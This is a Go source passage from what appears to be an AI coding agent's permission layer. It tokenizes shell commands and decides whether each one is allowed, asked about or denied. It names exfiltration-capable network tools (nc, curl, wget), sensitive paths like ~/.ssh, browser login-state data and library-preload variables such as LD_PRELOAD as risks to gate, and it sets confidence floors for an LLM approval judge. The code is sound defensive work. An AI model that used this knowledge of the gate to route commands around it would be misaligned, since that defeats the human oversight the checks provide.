		j++
	}
	if j == i+2 {
		// Bare "&" with no fd target — leave it for the '&' operator handler.
		return i
	}
	*op += string(runes[i+1 : j])
	return j - 1
}

func isInputRedirectionOp(op string) bool {
	if op == "<" {
		return true
	}
	return strings.HasSuffix(op, "<") && !strings.HasPrefix(op, "<<")
}

func tokenizeShell(input string) ([]shellToken, error) {
	var tokens []shellToken
	var current strings.Builder

	runes := []rune(input)
	n := len(runes)

	inSingle := false
	inDouble := false
	escaped := false

	// pendingGlue: the last token was a substitution and no word boundary has
	// been crossed since, so the next word continues the same shell word.
	pendingGlue := false
	emitWord := func() {
		if current.Len() > 0 {
			tokens = append(tokens, shellToken{typ: tokWord, value: current.String(), glued: pendingGlue})
			current.Reset()
		}
		pendingGlue = false
	}
	// emitExpansion emits a $(…)/`…`/$((…)) token, marking it glued when it
	// continues a word in progress or directly follows another expansion.
	emitExpansion := func(typ shellTokenType, value string) {
		glued := current.Len() > 0 || pendingGlue
		emitWord()
		tokens = append(tokens, shellToken{typ: typ, value: value, glued: glued})
		pendingGlue = true
	}

	for i := 0; i < n; i++ {
		r := runes[i]

		if escaped {
			current.WriteRune(r)
			escaped = false
			continue
		}

		if r == '\\' && !inSingle {
			if inDouble {
				if i+1 < n && (runes[i+1] == '"' || runes[i+1] == '\\' || runes[i+1] == '$' || runes[i+1] == '`') {
					escaped = true
					continue
				} else {
					current.WriteRune(r)
					continue
				}
			} else {
				escaped = true
				continue
			}
		}

		if inSingle {
			if r == '\'' {
				inSingle = false
			} else {
				current.WriteRune(r)
			}
			continue
		}

		if inDouble {
			if r == '$' && i+2 < n && runes[i+1] == '(' && runes[i+2] == '(' {
				expr, endIdx, err := parseArithmetic(runes, i)
				if err != nil {
					return nil, err
				}
				emitExpansion(tokArith, expr)
				i = endIdx
				continue
			}
			if r == '$' && i+1 < n && runes[i+1] == '(' {
				sub, endIdx, err := parseParenthesis(runes, i+1)
				if err != nil {
					return nil, err
				}
				emitExpansion(tokSubst, sub)
				i = endIdx
				continue
			}
			if r == '`' {
				sub, endIdx, err := parseBackticks(runes, i)
				if err != nil {
					return nil, err
				}
				emitExpansion(tokSubst, sub)
				i = endIdx
				continue
			}
			if r == '"' {
				inDouble = false
			} else {
				current.WriteRune(r)
			}
			continue
		}

		switch r {
		case '\'':
			inSingle = true
		case '"':
			inDouble = true
		case '`':
			sub, endIdx, err := parseBackticks(runes, i)
			if err != nil {
				return nil, err
			}
			emitExpansion(tokSubst, sub)
			i = endIdx
		case '$':
			if i+2 < n && runes[i+1] == '(' && runes[i+2] == '(' {
				expr, endIdx, err := parseArithmetic(runes, i)
				if err != nil {
					return nil, err
				}
				emitExpansion(tokArith, expr)
				i = endIdx
			} else if i+1 < n && runes[i+1] == '(' {
				sub, endIdx, err := parseParenthesis(runes, i+1)
				if err != nil {
					return nil, err
				}
				emitExpansion(tokSubst, sub)
				i = endIdx
			} else {
				current.WriteRune(r)
			}
		case '&':
			emitWord()
			if i+1 < n && runes[i+1] == '>' {
				// &> / &>> : redirect both stdout and stderr to the next word.
				if i+2 < n && runes[i+2] == '>' {
					tokens = append(tokens, shellToken{typ: tokRedir, value: "&>>"})
					i += 2
				} else {
					tokens = append(tokens, shellToken{typ: tokRedir, value: "&>"})
					i++
				}
			} else if i+1 < n && runes[i+1] == '&' {
				tokens = append(tokens, shellToken{typ: tokOp, value: "&&"})
				i++
			} else {
				tokens = append(tokens, shellToken{typ: tokOp, value: "&"})
			}
		case '|':
			emitWord()
			if i+1 < n && runes[i+1] == '|' {
				tokens = append(tokens, shellToken{typ: tokOp, value: "||"})
				i++
			} else {
				tokens = append(tokens, shellToken{typ: tokOp, value: "|"})
			}
		case ';':
			emitWord()
			tokens = append(tokens, shellToken{typ: tokOp, value: ";"})
		case '\n', '\r':
			// An unquoted newline terminates a command, exactly like ';'. This
			// makes each line of a multi-line script evaluate as its own command
			// (so an allowed `sed` line isn't merged with the next), and lets the
			// '#' comment-skip above drop whole comment lines. Quoted newlines
			// (inside "...", the body of `python3 -c "..."`, etc.) never reach
			// here — they're consumed by the inDouble/inSingle branches.
			emitWord()
			tokens = append(tokens, shellToken{typ: tokOp, value: ";"})
		case '(':
			emitWord()
			tokens = append(tokens, shellToken{typ: tokLeftParen, value: "("})
		case ')':
			emitWord()
			tokens = append(tokens, shellToken{typ: tokRightParen, value: ")"})
		case '>':
			emitWord()
			op := ">"
			if i+1 < n && runes[i+1] == '>' {
				op = ">>"
				i++
			}
			i = absorbFdDup(runes, n, i, &op)
			tokens = append(tokens, shellToken{typ: tokRedir, value: op})
		case '<':
			emitWord()
			tokens = append(tokens, shellToken{typ: tokRedir, value: "<"})
		case '#':
			// An unquoted '#' at a word boundary begins a comment that runs to
			// end-of-line (POSIX). Skip it so the comment isn't tokenized as a
			// command word named "#" (which surfaced as a bogus `bash prefix "#"`
			// ASK that escalated otherwise-allowed multi-line scripts). A '#' in
			// the middle of a word (e.g. a URL fragment "host/#frag") stays
			// literal.
			if current.Len() == 0 {
				for i+1 < n && runes[i+1] != '\n' {
					i++
				}
			} else {
				current.WriteRune(r)
			}
		case '1', '2':
			if i+1 < n && runes[i+1] == '>' {
				emitWord()
				op := string(r) + ">"
				i++ // consume the '>'
				if i+1 < n && runes[i+1] == '>' {
					op = string(r) + ">>"
					i++
				}
				// Absorb an fd-duplication target so "2>&1" is one redirect
				// token, not a "2>" redirect plus a "&" operator plus a "1"
				// command word (which surfaced as a bogus `bash prefix "1"`).
				i = absorbFdDup(runes, n, i, &op)
				tokens = append(tokens, shellToken{typ: tokRedir, value: op})
			} else {
				current.WriteRune(r)
			}
		default:
			if unicode.IsSpace(r) {
				emitWord()
			} else {
				current.WriteRune(r)
			}
		}
	}
	emitWord()
	return tokens, nil
}

// parseArithmetic consumes a `$(( ... ))` arithmetic expansion beginning at
// `start` (which points at the '$'), returning the inner expression and the
// index of the final ')'. Depth counting starts at 2 for the doubled opening
// paren and, unlike parseParenthesis, treats every '(' as nesting depth —
// including the '(' of a nested command substitution — so the closing "))"
// pair is matched correctly and the expression body is returned verbatim.
func parseArithmetic(runes []rune, start int) (string, int, error) {
	depth := 2
	inSingle := false
	inDouble := false
	escaped := false
	var content strings.Builder

	n := len(runes)
	for i := start + 3; i < n; i++ {
		r := runes[i]
		if escaped {
			content.WriteRune(r)
			escaped = false
			continue
		}
		if r == '\\' && !inSingle {
			content.WriteRune(r)
			escaped = true
			continue
		}
		if inSingle {
			if r == '\'' {
				inSingle = false
			}
			content.WriteRune(r)
			continue
		}
		if inDouble {
			if r == '"' {
				inDouble = false
			}
			content.WriteRune(r)
			continue
		}

		switch r {
		case '\'':
			inSingle = true
			content.WriteRune(r)
		case '"':
			inDouble = true
			content.WriteRune(r)
		case '(':
			depth++
			content.WriteRune(r)
		case ')':
			depth--
			if depth == 0 {
				return content.String(), i, nil
			}
			content.WriteRune(r)
		default:
			content.WriteRune(r)
		}
	}
	return "", 0, fmt.Errorf("unbalanced arithmetic expansion")
}

func parseParenthesis(runes []rune, start int) (string, int, error) {
	depth := 1
	inSingle := false
	inDouble := false
	escaped := false
	var content strings.Builder

	n := len(runes)
	for i := start + 1; i < n; i++ {
		r := runes[i]
		if escaped {
			content.WriteRune(r)
			escaped = false
			continue
		}
		if r == '\\' && !inSingle {
			content.WriteRune(r)
			escaped = true
			continue
		}
		if inSingle {
			if r == '\'' {
				inSingle = false
			}
			content.WriteRune(r)
			continue
		}
		if inDouble {
			if r == '"' {
				inDouble = false
			}
			content.WriteRune(r)
			continue
		}

		switch r {
		case '\'':
			inSingle = true
			content.WriteRune(r)
		case '"':
			inDouble = true
			content.WriteRune(r)
		case '(':
			depth++
			content.WriteRune(r)
		case ')':
			depth--
			if depth == 0 {
				return content.String(), i, nil
			}
			content.WriteRune(r)
		default:
			content.WriteRune(r)
		}
	}
	return "", 0, fmt.Errorf("unbalanced parenthesis in command substitution")
}

func parseBackticks(runes []rune, start int) (string, int, error) {
	inSingle := false
	inDouble := false
	escaped := false
	var content strings.Builder

	n := len(runes)
	for i := start + 1; i < n; i++ {
		r := runes[i]
		if escaped {
			content.WriteRune(r)
			escaped = false
			continue
		}
		if r == '\\' && !inSingle {
			content.WriteRune(r)
			escaped = true
			continue
		}
		if inSingle {
			if r == '\'' {
				inSingle = false
			}
			content.WriteRune(r)
			continue
		}
		if inDouble {
			if r == '"' {
				inDouble = false
			}
			content.WriteRune(r)
			continue
		}

		switch r {
		case '\'':
			inSingle = true
			content.WriteRune(r)
		case '"':
			inDouble = true
			content.WriteRune(r)
		case '`':
			return content.String(), i, nil
		default:
			content.WriteRune(r)
		}
	}
	return "", 0, fmt.Errorf("unbalanced backticks in command substitution")
}

func parseSingleCommandTokens(tokens []shellToken) *parsedShellCommand {
	var cmd parsedShellCommand
	var remaining []shellToken

	for i := 0; i < len(tokens); i++ {
		tok := tokens[i]
		if tok.typ == tokRedir {
			if i+1 < len(tokens) && tokens[i+1].typ == tokWord {
				target := tokens[i+1].value
				cmd.redirections = append(cmd.redirections, target)
				if isInputRedirectionOp(tok.value) {
					cmd.stdinRedirections = append(cmd.stdinRedirections, target)
				}
				i++
			}
		} else {
			remaining = append(remaining, tok)
		}
	}

	if len(remaining) == 0 {
		return nil
	}

	idx := 0
	for idx < len(remaining) {
		tok := remaining[idx]
		if tok.typ == tokWord && strings.Contains(tok.value, "=") {
			// Fold glued substitutions/words into the value: `DB="$(cmd)/x"`
			// is one assignment, not `DB=` plus a command named `$(cmd)`.
			// (The substitution's inner commands are already fragments.)
			value := tok.value
			idx++
			for idx < len(remaining) && remaining[idx].glued {
				switch next := remaining[idx]; next.typ {
				case tokWord:
					value += next.value
				case tokSubst:
					value += "$(" + next.value + ")"
				}
				idx++
			}
			cmd.envVars = append(cmd.envVars, value)
		} else {
			break
		}
	}

	for idx < len(remaining) {
		tok := remaining[idx]
		if tok.typ == tokWord {
			cmd.cmdWords = append(cmd.cmdWords, tok.value)
		} else if tok.typ == tokSubst {
			cmd.cmdWords = append(cmd.cmdWords, "$("+tok.value+")")
		}
		idx++
	}

	if len(cmd.cmdWords) == 0 && len(cmd.envVars) == 0 && len(cmd.redirections) == 0 {
		return nil
	}

	return &cmd
}

func rebuildCommandLine(fields []string) string {
	var parts []string
	for _, f := range fields {
		if f == "" {
			parts = append(parts, `""`)
			continue
		}
		needsQuote := false
		for _, r := range f {
			if unicode.IsSpace(r) || strings.ContainsRune(`'"&|;><()*?[$`, r) {
				needsQuote = true
				break
			}
		}
		if needsQuote {
			escaped := strings.ReplaceAll(f, `"`, `\"`)
			parts = append(parts, `"`+escaped+`"`)
		} else {
			parts = append(parts, f)
		}
	}
	return strings.Join(parts, " ")
}

// targetExists reports whether the fully-resolved target exists on disk. The
// resolution covers every spelling the read tool accepts — an already-absolute
// path, a `~`-prefixed path, and a workDir-relative path — so a plain absolute
// (non-prefixed) path is considered fully too, not just relative/prefixed ones.
func targetExists(pm *PermissionManager, raw string) (bool, error) {
	resolved := resolvePath(raw, pm.relBase())
	_, err := os.Stat(resolved)
	return err == nil, err
}

func resolvePath(path string, workDir string) string {
	if strings.HasPrefix(path, "~") {
		home := os.Getenv("HOME")
		if home != "" {
			if path == "~" {
				return home
			}
			if strings.HasPrefix(path, "~/") {
				return filepath.Join(home, path[2:])
			}
		}
	}
	if !filepath.IsAbs(path) {
		return filepath.Join(workDir, path)
	}
	return path
}

// lineNumericVars holds the integer assignments from every fragment of the
// command line being judged (see the caller). It is threaded in because a
// loopback URL's "$p" port depends on an assignment the parser put in a
// different fragment — or in a `for` header it discarded.
func (pm *PermissionManager) decideSingleCommand(args json.RawMessage, cmd parsedShellCommand, lineNumericVars map[string]bool, persist bool) PermissionDecision {
	// Check env variables for path values. Every assignment is examined: a
	// sensitive path returns at once, otherwise a non-exempt out-of-scope path
	// outranks an exempt (judge-eligible) one.
	var envAsk *PermissionRequest
	for _, env := range cmd.envVars {
		name, resolved, sensitive, flagged := pm.envPathFlag(env)
		if !flagged {
			continue
		}
		if sensitive {
			pm.emitDebug("perm", fmt.Sprintf("decideSingleCommand ASK (env sensitive): env=%s path=%s", env, resolved))
			return PermissionDecision{
				Level:   PermissionAsk,
				Request: envVarPermissionRequest(args, rebuildCommandLine(cmd.cmdWords), resolved, true, name),
			}
		}
		req := envVarPermissionRequest(args, rebuildCommandLine(cmd.cmdWords), resolved, false, name)
		if envAsk == nil || (envAsk.JudgeEligible && !req.JudgeEligible) {
			envAsk = req
		}
	}
	if envAsk != nil {
		pm.emitDebug("perm", fmt.Sprintf("decideSingleCommand ASK (env out-of-scope): rule=%s path=%s", envAsk.Rule, envAsk.OutOfScopePath))
		return PermissionDecision{Level: PermissionAsk, Request: envAsk}
	}

	// Check redirections
	for _, path := range cmd.redirections {
		if isAllowedDevicePath(path) {
			continue
		}
		resolved := resolvePath(path, pm.relBase())
		if !isWithinAllowedScope(pm, resolved) {
			pm.emitDebug("perm", fmt.Sprintf("decideSingleCommand ASK (redirect out-of-scope): path=%s", resolved))
			return PermissionDecision{
				Level:   PermissionAsk,
				Request: redirectionPermissionRequest(args, rebuildCommandLine(cmd.cmdWords), resolved, false),
			}
		}
		if isSensitivePath(resolved) {
			pm.emitDebug("perm", fmt.Sprintf("decideSingleCommand ASK (redirect sensitive): path=%s", resolved))
			return PermissionDecision{
				Level:   PermissionAsk,
				Request: redirectionPermissionRequest(args, rebuildCommandLine(cmd.cmdWords), resolved, true),
			}
		}
	}

	if len(cmd.cmdWords) == 0 {
		return PermissionDecision{Level: PermissionAllow}
	}

	command := rebuildCommandLine(cmd.cmdWords)
	if isHardBlockedCommand(command) {
		pm.emitDebug("perm", fmt.Sprintf("decideSingleCommand DENY (hard-blocked): command=%q", command))
		return PermissionDecision{Level: PermissionDeny, HardDeny: true, DenyReason: "hard-blocked shell command"}
	}

	prefix := cmd.cmdWords[0]

	// rulePrefix is the granularity at which an "always allow" rule is offered
	// and matched. It is the NARROWEST prefix the command itself supports
	// ("npm run build" rather than "npm"), so the default rule is never broader
	// than what the user approved. The full candidate list rides on the ask so
	// the dialog can offer broader alternatives. Git stays at two words — a bare
	// "git" allow is rejected by ValidateBashPrefixRule and would leave the
	// dialog looping forever. When no candidate is derivable (compound fragment,
	// wrapper, control keyword) it falls back to the first word.
	rulePrefix := prefix
	candidates := BashPrefixCandidates(command)
	if len(candidates) > 0 {
		rulePrefix = candidates[0]
	} else if prefix == "git" {
		if idx := gitSubcommandIndex(cmd.cmdWords); idx != -1 {
			rulePrefix = "git " + cmd.cmdWords[idx]
		} else if len(cmd.cmdWords) >= 2 {
			rulePrefix = prefix + " " + cmd.cmdWords[1]
		}
	}

	// Explicit user bans win over the hardcoded "harmful" ask-list below — a
	// user who has run "/ban add git stash" wants it silently denied, not
	// asked about every time. Checked first so the harmful-command ask can't
	// shadow an explicit deny rule.
	if deniedPrefix, ok := pm.matchBashPrefixRule(cmd.cmdWords, PermissionDeny); ok {
		pm.emitDebug("perm", fmt.Sprintf("decideSingleCommand DENY (banned prefix rule): prefix=%s", deniedPrefix))
		return PermissionDecision{Level: PermissionDeny, HardDeny: true, DenyReason: fmt.Sprintf("user-defined bash ban %q", deniedPrefix)}
	}

	// Harmful operations (git revert/stash/reset/clean/checkout/restore/switch,
	// git push/pull --force, exfiltration) always require explicit human
	// approval and must never auto-allow — even when a broader prefix rule or a
	// tool-level "bash" allow would otherwise permit them (e.g. a persisted
	// "git push" rule must not auto-approve "git push --force").
	if isHarmfulBashCommandWithVars(command, lineNumericVars) {
		pm.emitDebug("perm", fmt.Sprintf("decideSingleCommand ASK (harmful): command=%q", command))
		return PermissionDecision{Level: PermissionAsk, Request: bashPermissionRequest(args, command, rulePrefix, candidates)}
	}

	// Claude ask/allow are evaluated after harmful (so force-push stays ask)
	// but before ocode's own auto-allow lists, so an explicit project
	// permission like "Bash(git push *)" is honoured without prompting.
	if pm.claudeIsAsk(command) {
		pm.emitDebug("perm", fmt.Sprintf("decideSingleCommand ASK (claude ask): command=%q", command))
		return PermissionDecision{Level: PermissionAsk, Request: bashPermissionRequest(args, command, rulePrefix, candidates)}
	}
	if pm.claudeIsAllowed(command) {
		pm.emitDebug("perm", fmt.Sprintf("decideSingleCommand ALLOW (claude allow): command=%q", command))
		return PermissionDecision{Level: PermissionAllow}
	}

	// Loopback netcat (127.0.0.0/8, ::1, localhost) stays on-host and cannot
	// exfiltrate data off-machine, so it is auto-allowed without prompting —
	// this is the one nc variant we treat as safe (it is never "harmful").
	if isLoopbackNetcat(command) {
		pm.emitDebug("perm", fmt.Sprintf("decideSingleCommand ALLOW (loopback nc): command=%q", command))
		return PermissionDecision{Level: PermissionAllow}
	}

	// Loopback curl, wget, and httpie (targeting 127.0.0.0/8, ::1, localhost)
	// stay on-host and cannot exfiltrate data off-machine, so they are
	// auto-allowed without prompting — same rationale as loopback nc.
	if isLoopbackNetworkCommandWithVars(command, lineNumericVars) {
		pm.emitDebug("perm", fmt.Sprintf("decideSingleCommand ALLOW (loopback network): command=%q", command))
		return PermissionDecision{Level: PermissionAllow}
	}

	// Formatter, linter, type-checker, and test-runner flags can load code or
	// select outside-root paths. NODE_OPTIONS and GOFLAGS reach every process
	// the command starts, so their check runs for any command. Check all of
	// them before the temp-dir and subcommand shortcuts so a test-shaped
	// escape hatch cannot inherit a static allow.
	devName, devArgs, isDev := developmentToolInvocation(cmd.cmdWords, pm.relBase(), pm.workDir)
	if (isDev && !pm.developmentToolArgsAllowed(devName, devArgs)) || !goCommandFlagsAllowed(cmd.cmdWords) || !pm.developmentToolEnvAllowed(devName, cmd.envVars) {
		pm.emitDebug("perm", fmt.Sprintf("decideSingleCommand ASK (development-tool flag): tool=%s command=%q", devName, command))
		req := bashPermissionRequest(args, command, rulePrefix, candidates)
		req.Summary = "Development-tool safety gate rejected a risky flag, environment override, unresolved variable, or outside-root path; saved prefix rules do not cover this shape."
		return PermissionDecision{Level: PermissionAsk, Request: req}
	}

	// 1. Temp directory operations are always allowed (cross-platform)
	// Check if all path arguments in the command reference temp directories.
	if allArgsAreTempDirs(cmd.cmdWords) {
		pm.emitDebug("perm", fmt.Sprintf("decideSingleCommand ALLOW (all args are temp dirs): command=%q", command))
		return PermissionDecision{Level: PermissionAllow}
	}

	// One immutable snapshot for every prefix lookup below, so the five
	// lookups in this section all agree on the same rule set even if a
	// concurrent settings save or /ban swaps the map mid-decision.
	rules := pm.bashPrefixSnapshot()

	// 2. Persisted in-root rule
	if level, exists := rules[bashInRootKey(prefix, pm.workDir)]; exists {
		if level == PermissionAllow && canAutoAllowInRoot(pm, command, prefix) {
			pm.emitDebug("perm", fmt.Sprintf("decideSingleCommand ALLOW (in-root): prefix=%s", prefix))
			return PermissionDecision{Level: PermissionAllow}
		}
	}

	// 3. Explicit prefix rule. A broad single-word deny (e.g. "git" => deny)
	// governs every subcommand and must win over any granular allow.
	if level, exists := rules[prefix]; exists && level == PermissionDeny {
		pm.emitDebug("perm", fmt.Sprintf("decideSingleCommand DENY (broad prefix rule): prefix=%s", prefix))
		return PermissionDecision{Level: PermissionDeny, HardDeny: true, DenyReason: fmt.Sprintf("user-defined bash ban %q", prefix)}
	}
	// Then the granular rulePrefix (e.g. "git push"), which carries always-allow.
	if level, exists := rules[rulePrefix]; exists {
		// A "git stash" deny bans the mutating family only; the read-only
		// inspection forms are carved out of the ban (the same condition
		// matchBashPrefixRule applies) and fall through to the subcommand
		// allowlist below instead of being denied here. A broad "git" deny is
		// handled above and still blocks them.
		if !(level == PermissionDeny && len(cmd.cmdWords) >= 2 &&
			rulePrefix == "git stash" && isReadOnlyGitStashForm(cmd.cmdWords[2:])) {
			if level == PermissionAsk {
				pm.emitDebug("perm", fmt.Sprintf("decideSingleCommand ASK (prefix rule): prefix=%s", rulePrefix))
				return PermissionDecision{Level: PermissionAsk, Request: bashPermissionRequest(args, command, rulePrefix, candidates)}
			}
			pm.emitDebug("perm", fmt.Sprintf("decideSingleCommand %s (prefix rule): prefix=%s", level, rulePrefix))
			if level == PermissionDeny {
				return PermissionDecision{Level: level, DenyReason: fmt.Sprintf("user-defined bash ban %q", rulePrefix)}
			}
			return PermissionDecision{Level: level}
		}
	}
	// A broader allow chosen from the candidate list (e.g. "npm run" for
	// "npm run build") must be honoured here, not only the exact rulePrefix key:
	// rulePrefix is recomputed per invocation, so an exact-key-only lookup would
	// re-ask every time and make the dialog loop.
	if _, ok := matchBashPrefixRuleWordsIn(rules, cmd.cmdWords, PermissionAllow); ok {
		pm.emitDebug("perm", fmt.Sprintf("decideSingleCommand ALLOW (broader prefix rule): tool=bash command=%q", command))
		return PermissionDecision{Level: PermissionAllow}
	}
	// A path-qualified binary in a trusted location inherits its bare-name
	// allow rule (./node_modules/.bin/vp under a "vp" rule).
	if bin := trustedToolBasename(prefix, pm.relBase(), pm.workDir); bin != "" && rules[bin] == PermissionAllow {
		pm.emitDebug("perm", fmt.Sprintf("decideSingleCommand ALLOW (trusted path prefix rule): prefix=%s path=%s", bin, prefix))
		return PermissionDecision{Level: PermissionAllow}
	}
	// Finally a broad single-word ask rule (only reached when rulePrefix differs,
	// i.e. git; a broad "git" allow cannot persist so only Ask remains here).
	if rulePrefix != prefix {
		if level, exists := rules[prefix]; exists && level == PermissionAsk {
			pm.emitDebug("perm", fmt.Sprintf("decideSingleCommand ASK (broad prefix rule): prefix=%s", prefix))
			return PermissionDecision{Level: PermissionAsk, Request: bashPermissionRequest(args, command, rulePrefix, candidates)}
		}
	}

	// 4. Path-scoped auto-allow
	if bashAutoAllowPrefixes[prefix] {
		if canAutoAllowWithMode(pm, command, prefix, persist) {
			pm.emitDebug("perm", fmt.Sprintf("decideSingleCommand ALLOW (auto-allow): prefix=%s", prefix))
			return PermissionDecision{Level: PermissionAllow}
		}
		if pm.installedAppsListingAllowed(cmd, prefix) {
			pm.emitDebug("perm", fmt.Sprintf("decideSingleCommand ALLOW (read-only installed-app listing): prefix=%s", prefix))
			return PermissionDecision{Level: PermissionAllow}
		}
		pm.emitDebug("perm", fmt.Sprintf("decideSingleCommand ASK (auto-allow, not in root): prefix=%s", prefix))
		if outPath := firstOutOfScopePath(pm, command, prefix); outPath != "" {
			pm.emitDebug("perm", fmt.Sprintf("decideSingleCommand ASK (out-of-scope path): prefix=%s path=%s", prefix, outPath))
			return PermissionDecision{Level: PermissionAsk, Request: bashPathPermissionRequest(args, command, outPath)}
		}
		return PermissionDecision{Level: PermissionAsk, Request: bashPermissionRequest(args, command, prefix, candidates)}
	}

	// 4. Argless commands
	if bashAlwaysAllow[prefix] {
		pm.emitDebug("perm", fmt.Sprintf("decideSingleCommand ALLOW (always-allow): prefix=%s", prefix))
		return PermissionDecision{Level: PermissionAllow}
	}

	// 5. Subcommand-pinned allowlist
	if matchSubcommandAllow(command, pm.relBase(), pm.workDir) {
		pm.emitDebug("perm", fmt.Sprintf("decideSingleCommand ALLOW (subcommand allowlist): command=%q", command))
		return PermissionDecision{Level: PermissionAllow}
	}

	// 6. Fall through to tool-level rule
	level := pm.Check("bash")
	if level == PermissionAsk {
		pm.emitDebug("perm", fmt.Sprintf("decideSingleCommand ASK (tool rule): prefix=%s", rulePrefix))
		return PermissionDecision{Level: PermissionAsk, Request: bashPermissionRequest(args, command, rulePrefix, candidates)}
	}
	pm.emitDebug("perm", fmt.Sprintf("decideSingleCommand %s (tool rule): prefix=%s", level, prefix))
	if level == PermissionDeny {
		return PermissionDecision{Level: level, DenyReason: "permissions.tools.bash = deny"}
	}
	return PermissionDecision{Level: level}
}

func redirectionPermissionRequest(args json.RawMessage, command, resolved string, isSensitive bool) *PermissionRequest {
	rule := "bash.redirection.out_of_scope"
	outPath := resolved
	if isSensitive {
		// Never offer to persist access to a sensitive path (e.g. ~/.ssh).
		rule = "bash.redirection.sensitive_path"
		outPath = ""
	}
	return &PermissionRequest{
		ToolName:       "bash",
		Args:           args,
		Command:        command,
		Prefix:         "",
		Scope:          PermissionScopeTool,
		Rule:           rule,
		OutOfScopePath: outPath,
	}
}

func envVarPermissionRequest(args json.RawMessage, command, resolved string, isSensitive bool, envName string) *PermissionRequest {
	rule := "bash.env.out_of_scope"
	outPath := resolved
	if isSensitive {
		// Never offer to persist access to a sensitive path (e.g. ~/.ssh).
		rule = "bash.env.sensitive_path"
		outPath = ""
	}
	return &PermissionRequest{
		ToolName:       "bash",
		Args:           args,
		Command:        command,
		Prefix:         "",
		Scope:          PermissionScopeTool,
		Rule:           rule,
		OutOfScopePath: outPath,
		JudgeEligible:  !isSensitive && isToolchainLocationEnvVar(envName),
	}
}

// autoJudgeMinConfidenceDefault is the shared default confidence floor for every
// TypeSafe-backed judge: the auto-permission verdict (permission_typesafe.go),
// the interpreter-effects verifier (permission_interpreter.go), and the
// auto-continue triage (autocontinue_typesafe.go). A configured
// permissions.auto.min_confidence overrides it.
const autoJudgeMinConfidenceDefault = 0.80

// configuredAutoJudgeMinConfidence returns the explicit permissions.auto
// min_confidence and whether it was set (a positive value). Both the normal
// and opaque floor resolvers defer to it whenever it is present.
func (a *Agent) configuredAutoJudgeMinConfidence() (float64, bool) {
	if auto := a.autoPermissionConfig(); auto != nil && auto.MinConfidence > 0 {
		return auto.MinConfidence, true
	}
	return 0, false
}

// resolveAutoJudgeMinConfidence returns the configured confidence floor, or the
// shared default when unset. One policy value, one resolver.
func (a *Agent) resolveAutoJudgeMinConfidence() float64 {
	if v, ok := a.configuredAutoJudgeMinConfidence(); ok {
		return v
	}
	return autoJudgeMinConfidenceDefault
}

// autoJudgeOpaqueMinConfidenceDefault is the lower floor the auto-permission
// judge may clear for an OPAQUE request: one whose effects the judge itself
// could not establish and labelled with the truncated_or_unknown concern (a
// command head that is an undefined variable — "$g --version" — an unreadable
// script, or a flag whose effect cannot be determined). Opaque requests are
// exactly where a fixed 0.85 bar forwards correct, ordinary development
// commands to the human, so they clear 0.75 instead. It stays above TypeSafe's
// own "genuinely unsure / do not act" band (confidence < 0.5), so a coin-flip
// verdict still fails closed. It is a DEFAULT only: an explicit
// min_confidence always governs (see resolveAutoJudgeOpaqueMinConfidence).
const autoJudgeOpaqueMinConfidenceDefault = 0.75

// resolveAutoJudgeOpaqueMinConfidence returns the floor for an opaque request.
// An explicitly configured min_confidence always governs — stricter (0.95) or
// more permissive (0.5) alike — so the opaque relaxation can never silently
// loosen the user's own bar. Only an unset value falls back to the opaque
// default.
func (a *Agent) resolveAutoJudgeOpaqueMinConfidence() float64 {
	if v, ok := a.configuredAutoJudgeMinConfidence(); ok {
		return v
	}
	return autoJudgeOpaqueMinConfidenceDefault
}

// toolchainLocationEnvVars are env vars whose value is a pure cache directory
// of a toolchain: downloads or build outputs the tool keeps for reuse, not
// source, config or code it is configured to load from the path. An
// out-of-scope value is a normal part of running the tool, so the
// auto-permission judge decides rather than the deterministic out-of-scope
// veto. Deliberately excluded: vars that make the toolchain load code or
// config from the path (PYTHONPATH, NODE_PATH, GOROOT, GOENV, GOPATH,
// GOMODCACHE, JAVA_HOME, GEM_PATH, DOTNET_ROOT, MAVEN_HOME, GRADLE_USER_HOME,
// NUGET_PACKAGES) and install-target or output-target vars (GOBIN,
// NPM_CONFIG_PREFIX, BUN_INSTALL, CARGO_HOME, CARGO_TARGET_DIR, GEM_HOME,
// PNPM_HOME).
var toolchainLocationEnvVars = map[string]bool{
	"GOCACHE":          true,
	"NPM_CONFIG_CACHE": true, "YARN_CACHE_FOLDER": true, "PIP_CACHE_DIR": true, "UV_CACHE_DIR": true,
}

func isToolchainLocationEnvVar(name string) bool { return toolchainLocationEnvVars[name] }

// envPathFlag reports whether one env-var assignment ("NAME=value") carries a
// path that Decide must surface: a sensitive path (always), or a path outside
// the allowed scope. Shared by the ask builder and verifyAutoGrant so both
// judge the same assignments.
func (pm *PermissionManager) envPathFlag(env string) (name, resolved string, sensitive, flagged bool) {
	parts := strings.SplitN(env, "=", 2)
	if len(parts) != 2 || !isLikelyPathArg(parts[1]) {
		return "", "", false, false
	}
	resolved = resolvePath(parts[1], pm.relBase())
	if isSensitivePath(resolved) {
		return parts[0], resolved, true, true
	}
	if !isWithinAllowedScope(pm, resolved) {
		return parts[0], resolved, false, true
	}
	// Temp dirs are in scope for ordinary env vars, but a library-preload var
	// pointing into one loads attacker-writable code into the process.
	if isLibraryPreloadEnvVar(parts[0]) && isTempDir(resolved) {
		return parts[0], resolved, false, true
	}
	return "", "", false, false
}

// isLibraryPreloadEnvVar reports whether name makes the dynamic loader load
// libraries from the given path. Only these vars are flagged inside temp dirs.
func isLibraryPreloadEnvVar(name string) bool {
	switch name {
	case "LD_PRELOAD", "LD_AUDIT", "LD_LIBRARY_PATH",
		"DYLD_INSERT_LIBRARIES", "DYLD_LIBRARY_PATH", "DYLD_FRAMEWORK_PATH",
		"DYLD_FALLBACK_LIBRARY_PATH", "DYLD_FALLBACK_FRAMEWORK_PATH":
		return true
	}
	return false
}

// redirectionVetoReason returns why the redirection targets of command forbid
// an auto-grant, or "" when none do. A sensitive target that is still inside
// the allowed roots (e.g. <workdir>/.env) raises an Ask with no OutOfScopePath,
// so verifyAutoGrant needs this scan to keep the judge from approving it. Only
// secret material is vetoed: repo-metadata writes (.git/…) deliberately reach
// the judge. Every segment is scanned because Decide keeps only the first Ask.
func (pm *PermissionManager) redirectionVetoReason(command string) string {
	// Login-state data never gets an auto-grant, whatever the command: the
	// judge is an LLM, and an approved read would put cookies into a model
	// request. This is the bash-side veto, and verifyAutoGrant reaches it for
	// every bash judge approval.
	if hit := pm.loginStateBashHit(command); hit != "" {
		return "command touches browser login-state data: " + hit
	}
	parsed, err := parseShellCommandLine(command)
	if err != nil {
		return "command could not be parsed, so its redirection targets cannot be checked: " + err.Error()
	}
	for _, seg := range parsed {
		for _, path := range seg.redirections {
			if isAllowedDevicePath(path) {
				continue
			}
